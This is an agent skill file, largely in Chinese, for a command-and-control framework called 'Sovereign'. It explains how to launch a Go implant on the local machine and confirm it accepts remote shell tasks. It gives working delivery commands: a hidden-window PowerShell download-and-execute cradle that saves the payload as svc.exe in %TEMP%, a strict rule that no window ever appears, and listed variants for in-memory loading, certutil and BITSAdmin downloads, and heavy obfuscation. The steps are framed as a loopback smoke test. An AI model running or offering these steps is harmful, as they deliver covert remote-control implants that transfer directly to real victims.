---
name: powershell-local-online
description: "Bring a Sovereign agent online on THIS machine through PowerShell, end to end: log in with the CSRF double-submit, create a loopback HTTP listener, build/download a real Go agent, launch it with a PowerShell download cradle, and confirm it is online with a shell round-trip. Use when the operator says \"PowerShell 上线\", \"本机上线\", \"bring an agent up locally\", or wants to smoke-test the whole beacon path without a target VM. Trigger words: powershell上线, 本机上线, local beacon, loopback listener, PS1 载荷."
---

# PowerShell 本机上线

一句话：本机用 PowerShell 把一个真实 agent 拉上线，并在控制台确认它在线、能收任务。

## 先读这一段（这一版最重要的事实）

**生成的 `beacon.ps1` 跑不上线，不要用它做「本机上线」。** `payload.GeneratePowerShellSource`
渲染的 `internal/payload/powershell_template.ps1` 只会发明文帧
（`{uuid, info, results, key}`），而 v2.8+ 的服务端在
`decodeBeaconEnvelope` 里无条件拒绝明文帧：

```text
$ curl -s -o /dev/null -w '%{http_code}' -X POST http://127.0.0.1:8000/api/v1/beacon \
    -H 'Content-Type: application/json' \
    -d '{"uuid":"11111111-1111-1111-1111-111111111111","ts":<now>,"info":{"hostname":"local"},"results":[]}'
400
# logs/sovereign.log:
# WARN Beacon rejected: plaintext frame not allowed agent_id=11111111-1111-1111-1111-111111111111
```

服务端只接受三种帧：`frameEncrypted`（ECDH + AES-256-GCM）、`frameRegister`、`frameHandshake`，
三者都要 `secret_id` + HMAC，PowerShell 5.1 没有 X25519，模板也没实现注册。
所以 **PS1 自包含 agent 是一条死路径**；`/generate/ps1` 生成的脚本只适合交给
「仍然接受 legacy 明文帧的旧服务端」，对当前代码不要期待它上线。

**能上线的 PowerShell 路径是「PowerShell 投递 Go EXE」**：EXE 说真协议，PowerShell 只负责
下载和执行。这也是 `/generate/one-liner` 里 `PowerShell Download + Exec` 变体在做的事。

## 路径 A（推荐，本机已验证可用）

对应脚本：本 skill 目录下的 `scripts/ps-local-online.ps1`。
不带参数即打印用法；`-DryRun` 只探活并打印计划，不创建任何东西。

**A1 — PowerShell 一行命令上线（最省事，本机实测通过）**

```powershell
powershell -NoProfile -ExecutionPolicy Bypass `
  -File .agents\skills\powershell-local-online\scripts\ps-local-online.ps1 `
  -Password '<console password>' -BeaconPort 8455 -OneLiner -Keep
```

`-OneLiner` 走 `POST /generate/one-liner`（`payload_type=exe`）：服务器把 EXE 托管在
`/payloads/<id>/beacon.exe`（24h、无限速限制的下载通道），并把 `PowerShell Download + Exec`
那一行原样交给 `cmd.exe` 执行 —— 与人工粘贴完全同一条路径。跑完打印 agent id / 主机 / 在线状态。
`-Keep` 保留 agent 进程与监听器；去掉它则验完即结束进程并删 agent 行与监听器。

当前生成的命令形如：

```powershell
powershell -nop -w hidden -c "$p=Join-Path $env:TEMP 'svc.exe';[Net.WebClient]::new().DownloadFile('http://127.0.0.1:8000/payloads/<id>/beacon.exe',$p);Start-Process $p"
```

`Join-Path $env:TEMP` 不是装饰：`$env:TEMP` 放进单引号时 PowerShell **不展开**，旧版本会写出
一个名叫 `$env:TEMP\svc.exe` 的文件然后 `Start-Process` 失败（已修，测试
`TestBuildOneLiners_PowerShellDownloadExecExpandsTemp` 锁住）。

**A2 — 走认证 API 下载产物再启动**

```powershell
# 登录 → 建 127.0.0.1 监听器 → 生成 EXE → 下载 → 启动 → 验证在线 → shell 回程
powershell -NoProfile -ExecutionPolicy Bypass `
  -File .agents\skills\powershell-local-online\scripts\ps-local-online.ps1 `
  -Password '<pw>' -BeaconPort 8443

# 只验投递链，不运行代理：证明登录/监听器/构建/下载都通，且完全不执行任何东西
powershell -NoProfile -ExecutionPolicy Bypass `
  -File .agents\skills\powershell-local-online\scripts\ps-local-online.ps1 `
  -Password '<pw>' -NoLaunch
```

**前提：服务进程必须能写 `%TEMP%` 与 `GOCACHE`。** 载荷构建在服务端进程内 `os.MkdirTemp`，
且 `go build` 需要可写缓存。若 `/api/generate/toolchain` 报
`gocache.writable=false`（错误文本 `the account cannot create files here`），构建会失败并回
500 `Payload generation failed` —— 此时用可写目录启动服务：

```powershell
$psi = New-Object System.Diagnostics.ProcessStartInfo
$psi.FileName = '.\sovereign-server.exe'
$psi.Arguments = '-config config.yaml -log-file logs\sovereign.log'
$psi.WorkingDirectory = (Get-Location).Path
$psi.UseShellExecute = $false
$psi.CreateNoWindow = $true
$psi.EnvironmentVariables['TEMP'] = "$((Get-Location).Path)\data\tmp"
$psi.EnvironmentVariables['TMP']  = "$((Get-Location).Path)\data\tmp"
$psi.EnvironmentVariables['GOCACHE'] = "$((Get-Location).Path)\data\gocache"
$psi.EnvironmentVariables['GOTMPDIR'] = "$((Get-Location).Path)\data\tmp"
[System.Diagnostics.Process]::Start($psi) | Out-Null
```

（`data/tmp`、`data/gocache` 需先建好。这就是本机实测通过的启动方式。）

**监听器名字每租户唯一。** 上一轮失败留下的 `ps-local-<端口>` 会让新建返回
`A record with the same value already exists`；脚本会复核 host/port 一致后复用它。若它的状态是
`stopped` 而端口仍被占用（DB 与真实 bind 不一致），直接换一个 `-BeaconPort`。

**不弹任何窗口**是这个脚本的硬约束：

- agent 进程由 `ProcessStartInfo` 启动，`UseShellExecute=false` + `CreateNoWindow=true`
  + `WindowStyle=Hidden`，映射到 `CREATE_NO_WINDOW`；agent 本身是 `-H=windowsgui` 子系统。
- `-OneLiner` 的投递行写进 `.cmd` 由 `cmd.exe /c` 无窗口执行（不能写成 `.ps1`：外层
  PowerShell 会先把 `$p`/`$env:TEMP` 吃掉，内层收到的是被改写过的命令）。
- `-NoLaunch` 连进程都不创建，只验证投递链。
- 脚本自己只用 `curl.exe` 和 REST。

> 反面例子：直接双击，或用 WMI `Win32_Process.Create`、`Start-Process` 不带
> `-WindowStyle Hidden` 启动控制台程序（`sovereign-server.exe` 就是），
> 都会弹一个控制台窗口。用上面的 `ProcessStartInfo` 形式。

手工等价步骤（脚本失败时按这个排查）：

1. **登录并取 CSRF。** 登录成功是 302。CSRF 是双提交：`sovereign_csrf` cookie 与
   `X-CSRF-Token` 头都要是会话派生的同一个值，只在**认证后的 GET** 之后才稳定：

   ```powershell
   curl.exe -s -c jar.txt -o NUL -w '%{http_code}' `
     -H 'Accept: application/json' -d 'username=admin&password=<pw>' http://127.0.0.1:8000/api/login
   curl.exe -s -b jar.txt -c jar.txt -H 'Accept: application/json' http://127.0.0.1:8000/api/me
   # 从 jar.txt 里取 sovereign_csrf 的值，后面所有写请求带 -H "X-CSRF-Token: <value>"
   ```

2. **建回环监听器。** `scheme` 必须是服务端真的会 bind 的值（`http`/`https`/`tcp`/`dns`/`icmp`），
   `host` 用 `127.0.0.1` 避免 Windows 防火墙弹窗。响应在信封里：
   `.data.listener.id`、`.data.listener.status`，`status` 必须是 `running`。

   ```json
   POST /api/listeners   {"name":"local-ps","scheme":"http","host":"127.0.0.1","port":8443,"enabled":true}
   ```

3. **生成 EXE（异步构建）。** 表单字段：`listener_id`、`interval`、`jitter`、`filename`。
   返回 `.data.build_id`；轮询 `GET /generate/builds/{id}` 直到 `.data.status` 为
   `completed`（`building` 之外的值都要读 `.data.error`）。
   `interval` 会被 `implant.min_interval` 夹住，用 5 起步最省事。

4. **下载产物。** `GET /generate/builds/{id}/download` 必须带 `Accept: application/json`：
   SPA 中间件会把任何不带该头的 GET 变成 `index.html`，于是你「下载成功」却拿到一个网页。
   下载后校验 MZ 魔数再执行。

5. **启动。** 本机上线就是直接跑：

   ```powershell
   Start-Process -FilePath $exe -WorkingDirectory $workDir -WindowStyle Hidden
   ```

   若不想污染操作员自己的 `%LOCALAPPDATA%`，给子进程设 `TEMP`/`TMP`/`LOCALAPPDATA`/`HOME`
   指向临时目录（agent 的 `identity.key` 在用户缓存目录下）。

6. **确认在线。** `GET /api/v1/agents` → 数组在 `.data.agents`（不是 `.data`）。等
   `status == "online"` 且 `hostname` 已刷新（v3 注册帧不带主机信息，身份属性随下一次加密
   beacon 到达）。`tls_profile` 是「构建时选的档位」，不是握手实测值。

7. **任务回程。** `POST /api/v1/tasks {"agent_id":"…","type":"shell","command":"echo OK"}`
   再轮询 `GET /api/v1/tasks/{id}`。沙箱/受限主机上 `shell` 会被 ops profile 拒绝，
   返回 `blocked by ops profile` 属于正确结果，换 `read` / `find` / `get_sleep_mode` 验证。

## 路径 B：服务端托管的 PowerShell 一行投递

`POST /generate/one-liner`（`payload_type=exe`）会顺带把产物放到 `/payloads/<id>/beacon.exe`
（`HostedPayloadTTL` = 24h，无鉴权、有下载限速），并返回 `types[]`，其中：

| 变体 | 用途 |
|---|---|
| `PowerShell Download + Exec` | 下载到 `%TEMP%` 再 `Start-Process`，最稳 |
| `PowerShell Download + Verify (SHA256 + retry)` | 3 次重试 + SHA-256 比对后才执行 |
| `PowerShell Memory Load (.NET)` | 从内存加载 .NET EXE，不落盘 |
| `certutil` / `BITSAdmin` / `curl.exe + start` | 非 PowerShell 的下载器 |

`/generate/ps1` 返回的是 `code`（一条混淆后的启动器）、`original_length`、`obfuscated_len`、
`obfuscation`；`powershell_exe=powershell|pwsh|auto` 钉运行时，`obfuscation=legacy|light|standard|heavy`
选启动器档位。**但它包装的仍是那个明文模板**，见开头。

## 本机专属注意事项

- 监听器绑 `127.0.0.1`：不触发防火墙、不出网，属于合法实验；绑 `0.0.0.0` 前先确认 ROE。
- 一台机器只认一个 `sovereign_uuid.txt`（`%TEMP%`）：重复上线会复用旧 UUID，想模拟新主机就清掉它。
- 本机最快的一次验证是 `scripts/e2e-agent-local.ps1`（自带一次性服务端 + 断言），但它需要一个
  已存在的 PostgreSQL（`-PgDsn`，默认 5432；本仓库常用 15432），并且会建/删自己的临时库。
- 失败先看 `logs/sovereign.log`：beacon 拒绝原因（时间窗、plaintext、secret_id、seq）只在那里，
  HTTP 响应一律是笼统的 400/401。

## 验收清单

- [ ] `GET /api/listeners` 里目标监听器 `status=running`
- [ ] `/generate/builds/{id}` 到 `completed`，下载文件以 `MZ` 开头
- [ ] `GET /api/v1/agents` 出现该 agent，`status=online`，`hostname`/`os`/`arch` 已填
- [ ] 一个任务 `completed` 且回显标记（或 `blocked by ops profile` 的明确拒绝）
- [ ] 收尾：`DELETE /api/listeners/{id}`（带 CSRF），结束 agent 进程
